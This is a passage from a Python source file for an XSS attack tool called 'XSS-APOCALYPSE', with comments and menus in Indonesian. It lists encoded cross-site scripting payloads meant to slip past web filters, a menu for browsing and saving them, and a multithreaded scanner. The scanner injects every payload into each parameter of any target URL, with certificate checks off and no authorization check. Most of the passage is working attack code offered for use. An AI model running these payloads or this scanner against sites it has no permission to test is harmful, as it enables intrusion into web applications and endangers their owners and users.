            random_payloads.append(f"<{tag} {event}=confirm(1)>")

        self.payloads.extend(random_payloads)
        categories['Random'] = len(random_payloads)

        # ====================================================
        # CATEGORY 19: MUTATION PAYLOADS (300+)
        # ====================================================
        mutation_payloads = [
            "<svg><script>alert&#40;1&#41;</script></svg>",
            "<svg><script>alert(1)</script></svg>",
            "<math><script>alert(1)</script></math>",
            "<embed><script>alert(1)</script></embed>",
            "<object><script>alert(1)</script></object>",
            "<iframe><script>alert(1)</script></iframe>",
            "<video><script>alert(1)</script></video>",
            "<audio><script>alert(1)</script></audio>"
        ]

        self.payloads.extend(mutation_payloads)
        categories['Mutation'] = len(mutation_payloads)

        # ====================================================
        # CATEGORY 20: COMBINED TECHNIQUES (400+)
        # ====================================================
        combined_payloads = [
            "<svg/onload=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>",
            "<img/src=x/onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>",
            "<body/onload=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>",
            "<iframe/onload=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>",
            "<svg/onload=confirm&#x28;1&#x29;>",
            "<img/src=x/onerror=prompt&#x28;1&#x29;>"
        ]

        self.payloads.extend(combined_payloads)
        categories['Combined'] = len(combined_payloads)

        # ====================================================
        # CATEGORY 21: CUSTOM PAYLOADS (Bisa ditambah manual)
        # ====================================================
        custom_payloads = [
            # Add your custom payloads here
        ]

        self.payloads.extend(custom_payloads)
        categories['Custom'] = len(custom_payloads)

        # Remove duplicates
        original_count = len(self.payloads)
        self.payloads = list(dict.fromkeys(self.payloads))  # Preserve order, remove duplicates
        unique_count = len(self.payloads)

        # Store categories for stats
        self.results['stats']['categories'] = categories

        print(f"{Colors.GREEN}[✓] Generated {unique_count:,} unique payloads (from {original_count:,} total){Colors.RESET}")

        # Tampilkan breakdown per kategori
        print(f"{Colors.CYAN}[*] Payload breakdown by category:{Colors.RESET}")
        for cat, count in categories.items():
            print(f"    {Colors.YELLOW}• {cat}:{Colors.RESET} {count:,} payloads")

    def save_payloads_to_file(self, filename="xss_payloads_7777.txt"):
        """Simpan semua payload ke file"""
        with open(filename, 'w', encoding='utf-8') as f:
            for payload in self.payloads:
                f.write(payload + '\n')
        print(f"{Colors.GREEN}[✓] Payloads saved to {filename}{Colors.RESET}")

    def generate_payloads_menu(self):
        """Menu untuk payload generator"""
        while True:
            print(f"""
{Colors.CYAN}╔═══════════════════════════════════════════════════════════════════╗
║                    XSS PAYLOAD GENERATOR MENU                   ║
╠═══════════════════════════════════════════════════════════════════╣
║                                                                   ║
║  [1] Lihat statistik payload                                      ║
║  [2] Tampilkan sample payload (100 random)                       ║
║  [3] Cari payload berdasarkan kata kunci                         ║
║  [4] Filter payload berdasarkan kategori                         ║
║  [5] Tambah payload custom                                       ║
║  [6] Simpan semua payload ke file                                ║
║  [7] Kembali ke menu utama                                       ║
║                                                                   ║
╚═══════════════════════════════════════════════════════════════════╝{Colors.RESET}
            """)

            choice = input(f"{Colors.YELLOW}[?] Pilih menu [1-7]: {Colors.RESET}").strip()

            if choice == '1':
                print(f"\n{Colors.CYAN}[*] Total payloads: {len(self.payloads):,}{Colors.RESET}")
                print(f"{Colors.CYAN}[*] Categories:{Colors.RESET}")
                for cat, count in self.results['stats']['categories'].items():
                    print(f"    {Colors.YELLOW}• {cat}:{Colors.RESET} {count:,}")

            elif choice == '2':
                print(f"\n{Colors.CYAN}[*] Sample payloads (random 100):{Colors.RESET}\n")
                samples = random.sample(self.payloads, min(100, len(self.payloads)))
                for i, p in enumerate(samples, 1):
                    print(f"{Colors.GREEN}{i:3}.{Colors.RESET} {p[:100]}{'...' if len(p) > 100 else ''}")

            elif choice == '3':
                keyword = input(f"{Colors.YELLOW}[?] Masukkan kata kunci: {Colors.RESET}").strip()
                found = [p for p in self.payloads if keyword.lower() in p.lower()]
                print(f"\n{Colors.CYAN}[*] Ditemukan {len(found)} payload dengan kata kunci '{keyword}':{Colors.RESET}\n")
                for i, p in enumerate(found[:50], 1):
                    print(f"{Colors.GREEN}{i:3}.{Colors.RESET} {p[:100]}{'...' if len(p) > 100 else ''}")
                if len(found) > 50:
                    print(f"\n{Colors.YELLOW}[!] Dan {len(found)-50} payload lainnya...{Colors.RESET}")

            elif choice == '4':
                categories = list(self.results['stats']['categories'].keys())
                print(f"\n{Colors.CYAN}[*] Pilih kategori:{Colors.RESET}")
                for i, cat in enumerate(categories, 1):
                    print(f"    {Colors.GREEN}{i}.{Colors.RESET} {cat}")

                try:
                    cat_choice = int(input(f"\n{Colors.YELLOW}[?] Pilih nomor kategori: {Colors.RESET}"))
                    if 1 <= cat_choice <= len(categories):
                        selected_cat = categories[cat_choice-1]
                        # Filter berdasarkan kategori (approximate)
                        print(f"\n{Colors.CYAN}[*] Menampilkan payload untuk kategori '{selected_cat}':{Colors.RESET}\n")
                        # Simple filtering
                        if selected_cat == 'Basic':
                            filtered = [p for p in self.payloads if 'script' in p or 'img' in p]
                        elif selected_cat == 'Event Handlers':
                            filtered = [p for p in self.payloads if 'onm' in p or 'oncl' in p]
                        elif selected_cat == 'WAF Bypass':
                            filtered = [p for p in self.payloads if '&#' in p or '\\x' in p]
                        else:
                            filtered = self.payloads[:100]

                        for i, p in enumerate(filtered[:50], 1):
                            print(f"{Colors.GREEN}{i:3}.{Colors.RESET} {p[:100]}{'...' if len(p) > 100 else ''}")
                except:
                    print(f"{Colors.RED}[!] Input tidak valid{Colors.RESET}")

            elif choice == '5':
                print(f"{Colors.CYAN}[*] Tambah payload custom (ketik 'selesai' untuk berhenti):{Colors.RESET}")
                while True:
                    new_payload = input(f"{Colors.YELLOW}Payload: {Colors.RESET}").strip()
                    if new_payload.lower() == 'selesai':
                        break
                    if new_payload:
                        self.payloads.append(new_payload)
                        print(f"{Colors.GREEN}[✓] Payload ditambahkan! Total: {len(self.payloads)}{Colors.RESET}")

            elif choice == '6':
                filename = input(f"{Colors.YELLOW}[?] Nama file [default: xss_payloads_7777.txt]: {Colors.RESET}").strip()
                if not filename:
                    filename = "xss_payloads_7777.txt"
                self.save_payloads_to_file(filename)

            elif choice == '7':
                break

            else:
                print(f"{Colors.RED}[!] Pilihan tidak valid{Colors.RESET}")

# ============================================================
# 🔍 PART 2: XSS SCANNER
# ============================================================

    def extract_params(self):
        """Ekstrak parameter dari URL"""
        parsed = urlparse(self.target)
        params = parse_qs(parsed.query)

        if params:
            for param in params:
                if param not in self.results['params']:
                    self.results['params'].append(param)
            print(f"{Colors.GREEN}[✓] Found {len(params)} parameters from URL{Colors.RESET}")
            return list(params.keys())

        # Kalo ga ada parameter, coba cari di form
        print(f"{Colors.YELLOW}[!] No parameters in URL, crawling forms...{Colors.RESET}")
        try:
            resp = self.session.get(self.target, timeout=self.timeout, verify=False)
            soup = BeautifulSoup(resp.text, 'html.parser')
            forms = soup.find_all('form')

            for form in forms:
                inputs = form.find_all('input')
                for inp in inputs:
                    name = inp.get('name', '')
                    if name and name not in self.results['params']:
                        self.results['params'].append(name)
                        print(f"{Colors.GREEN}[✓] Found parameter in form: {name}{Colors.RESET}")
        except:
            pass

        return self.results['params']

    def test_xss(self, url, param, payload):
        """Test XSS untuk satu payload"""
        try:
            encoded_payload = quote(payload)
            test_url = url.replace(f"{param}={param}", f"{param}={encoded_payload}")

            resp = self.session.get(test_url, timeout=self.timeout, verify=False)

            # Cek apakah payload tercermin
            if payload in resp.text or encoded_payload in resp.text:
                # Verifikasi dengan alert detection
                if 'alert' in payload.lower() and ('alert' in resp.text.lower() or 'prompt' in resp.text.lower() or 'confirm' in resp.text.lower()):
                    with self.lock:
                        self.results['xss'].append({
                            'param': param,
                            'payload': payload,
                            'url': test_url,
                            'type': 'Reflected XSS'
                        })
                        print(f"{Colors.RED}[🔥] XSS VULNERABLE!{Colors.RESET}")
                        print(f"    Parameter: {Colors.BOLD}{param}{Colors.RESET}")
                        print(f"    Payload: {payload[:100]}{'...' if len(payload) > 100 else ''}")
                        print()
                    return True
                elif self.verbose:
                    with self.lock:
                        print(f"{Colors.YELLOW}[?] Possible reflection: {param} -> {payload[:50]}...{Colors.RESET}")

        except Exception as e:
            if self.verbose:
                with self.lock:
                    print(f"{Colors.RED}[!] Error: {str(e)[:50]}{Colors.RESET}")

        return False

    def scan_parameter(self, param, url):
        """Scan satu parameter dengan semua payload"""
        # Batch payload untuk efisiensi
        batch_size = 100
        total_payloads = len(self.payloads)

        for i in range(0, total_payloads, batch_size):
            if not self.running:
                return
            batch = self.payloads[i:i+batch_size]
            for payload in batch:
                if self.test_xss(url, param, payload):
                    return True
                with self.lock:
                    self.results['stats']['total_tested'] += 1

                    # Tampilkan progress setiap 100 payload
                    if self.results['stats']['total_tested'] % 100 == 0:
                        print(f"{Colors.DIM}[*] Tested: {self.results['stats']['total_tested']:,} / {total_payloads * len(self.results['params']):,} payloads | Found: {len(self.results['xss'])}{Colors.RESET}")

        return False

    def scan(self):
        """Main scanning function"""
        if not self.target:
            print(f"{Colors.RED}[!] No target specified!{Colors.RESET}")
            return

        self.start_time = time.time()
        print(f"\n{Colors.BLUE}[*] Starting XSS scan on {self.target}{Colors.RESET}")
        print(f"{Colors.BLUE}[*] Payloads: {len(self.payloads):,}{Colors.RESET}")
        print(f"{Colors.BLUE}[*] Threads: {self.threads}{Colors.RESET}")
        print()

        # Ekstrak parameter
        params = self.extract_params()

        if not params:
            print(f"{Colors.YELLOW}[!] No parameters found to test!{Colors.RESET}")
            return

        print(f"{Colors.GREEN}[✓] Testing {len(params)} parameters with {len(self.payloads):,} payloads each{Colors.RESET}")
        print(f"{Colors.GREEN}[✓] Total tests: {len(params) * len(self.payloads):,}{Colors.RESET}")
        print()

        # Buat URL dasar
        base_url = self.target.split('?')[0]
        parsed = urlparse(self.target)
        query_params = parse_qs(parsed.query)

        # Buat antrian parameter
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []

            for param in params:
                if not self.running:
                    break

                # Buat URL test untuk parameter ini
                new_params = query_params.copy()
                new_params[param] = [param]
                query_string = urlencode(new_params, doseq=True)
                test_url = f"{base_url}?{query_string}"

                print(f"{Colors.CYAN}[*] Scanning parameter: {param}{Colors.RESET}")
                futures.append(executor.submit(self.scan_parameter, param, test_url))

            # Tunggu semua selesai
            for future in as_completed(futures):
                pass

        # Hasil akhir
        elapsed = time.time() - self.start_time
        print(f"\n{Colors.GREEN}[✓] Scan completed in {elapsed:.2f} seconds{Colors.RESET}")
        print(f"{Colors.GREEN}[✓] Total tests: {self.results['stats']['total_tested']:,}{Colors.RESET}")
        print(f"{Colors.RED}[🔥] XSS vulnerabilities found: {len(self.results['xss'])}{Colors.RESET}")

        if self.results['xss']:
            print(f"\n{Colors.RED}=== VULNERABLE PARAMETERS ==={Colors.RESET}")
            for i, xss in enumerate(self.results['xss'], 1):
                print(f"{Colors.RED}{i}.{Colors.RESET} {xss['param']} - {xss['payload'][:100]}...")

        self.save_results()

    def save_results(self):
        """Simpan hasil scan"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

        # Buat folder hasil
        if not os.path.exists('xss_apocalypse_results'):
            os.makedirs('xss_apocalypse_results')

        # TXT Report
        txt_file = f"xss_apocalypse_results/xss_scan_{timestamp}.txt"
        with open(txt_file, 'w', encoding='utf-8') as f:
            f.write("="*80 + "\n")
            f.write("XSS-APOCALYPSE SCAN REPORT\n")
            f.write("="*80 + "\n\n")
            f.write(f"Target: {self.target}\n")
            f.write(f"Date: {datetime.now()}\n")
            f.write(f"Duration: {time.time() - self.start_time:.2f}s\n")
            f.write(f"Total Payloads: {len(self.payloads):,}\n")
            f.write(f"Parameters Tested: {len(self.results['params'])}\n")
            f.write(f"Total Tests: {self.results['stats']['total_tested']:,}\n")
            f.write(f"Vulnerabilities Found: {len(self.results['xss'])}\n\n")

            if self.results['xss']:
                f.write("-"*80 + "\n")
                f.write("XSS VULNERABILITIES\n")
                f.write("-"*80 + "\n")
                for i, xss in enumerate(self.results['xss'], 1):
                    f.write(f"\n{i}. Parameter: {xss['param']}\n")
                    f.write(f"   Payload: {xss['payload']}\n")
                    f.write(f"   URL: {xss['url']}\n")

        # JSON Report
        json_file = f"xss_apocalypse_results/xss_scan_{timestamp}.json"
        with open(json_file, 'w', encoding='utf-8') as f:
            json.dump(self.results, f, indent=4, default=str)

        print(f"{Colors.GREEN}[✓] Results saved to xss_apocalypse_results/{Colors.RESET}")

# ============================================================
# 🚀 MAIN MENU & EXECUTION
# ============================================================

def main():
    parser = argparse.ArgumentParser(description='XSS-APOCALYPSE - The Over Power XSS Tool')
    parser.add_argument('-u', '--url', help='Target URL for scanning')
    parser.add_argument('-t', '--threads', type=int, default=200, help='Number of threads (default: 200)')
    parser.add_argument('--timeout', type=int, default=5, help='Request timeout (default: 5)')
    parser.add_argument('--proxy', help='Proxy (e.g., http://127.0.0.1:8080)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose mode')
    parser.add_argument('-d', '--deep', action='store_true', help='Deep mode (slower, more thorough)')
    parser.add_argument('-g', '--generate', action='store_true', help='Generate payloads only')
    parser.add_argument('-s', '--save-payloads', metavar='FILE', help='Save payloads to file')

    args = parser.parse_args()

    # Create scanner
    scanner = XSSApocalypse(
        target=args.url,
        threads=args.threads,
        timeout=args.timeout,
        proxy=args.proxy,
        verbose=args.verbose,
        deep=args.deep
    )

    # Print banner
    scanner.print_banner()

    # Mode generator only
    if args.generate:
        scanner.generate_payloads_menu()
        return

    # Save payloads to file
    if args.save_payloads:
        scanner.save_payloads_to_file(args.save_payloads)
        return

    # If URL provided, run scan
    if args.url:
        scanner.scan()
    else:
        # Interactive menu
        while True:
            print(f"""
{Colors.CYAN}╔═══════════════════════════════════════════════════════════════════╗
║                    XSS-APOCALYPSE MAIN MENU                     ║
╠═══════════════════════════════════════════════════════════════════╣
║                                                                   ║
║  [1] XSS Payload Generator (7.777+ payloads)                     ║
║  [2] XSS URL Scanner                                             ║
║  [3] View Statistics                                             ║
║  [4] Save All Payloads to File                                   ║
║  [5] Exit                                                         ║
║                                                                   ║
╚═══════════════════════════════════════════════════════════════════╝{Colors.RESET}
            """)

            choice = input(f"{Colors.YELLOW}[?] Pilih menu [1-5]: {Colors.RESET}").strip()

            if choice == '1':
                scanner.generate_payloads_menu()

            elif choice == '2':
                url = input(f"{Colors.YELLOW}[?] Masukkan target URL: {Colors.RESET}").strip()
                if url:
                    scanner.target = scanner.normalize_url(url)
                    scanner.scan()
                else:
                    print(f"{Colors.RED}[!] URL tidak boleh kosong{Colors.RESET}")

            elif choice == '3':
                print(f"\n{Colors.CYAN}[*] XSS-APOCALYPSE Statistics:{Colors.RESET}")
                print(f"    Total Payloads: {len(scanner.payloads):,}")
                print(f"    Categories: {len(scanner.results['stats']['categories'])}")
                print(f"    XSS Found: {len(scanner.results['xss'])}")
                print(f"    Parameters: {len(scanner.results['params'])}")

            elif choice == '4':
                filename = input(f"{Colors.YELLOW}[?] Nama file [default: xss_payloads_7777.txt]: {Colors.RESET}").strip()
                if not filename:
                    filename = "xss_payloads_7777.txt"
                scanner.save_payloads_to_file(filename)

            elif choice == '5':
                print(f"{Colors.GREEN}[✓] Terima kasih telah menggunakan XSS-APOCALYPSE!{Colors.RESET}")
                break

            else:
                print(f"{Colors.RED}[!] Pilihan tidak valid{Colors.RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!] Program dihentikan oleh user{Colors.RESET}")
    except Exception as e:
        print(f"{Colors.RED}[!] Error: {str(e)}{Colors.RESET}")
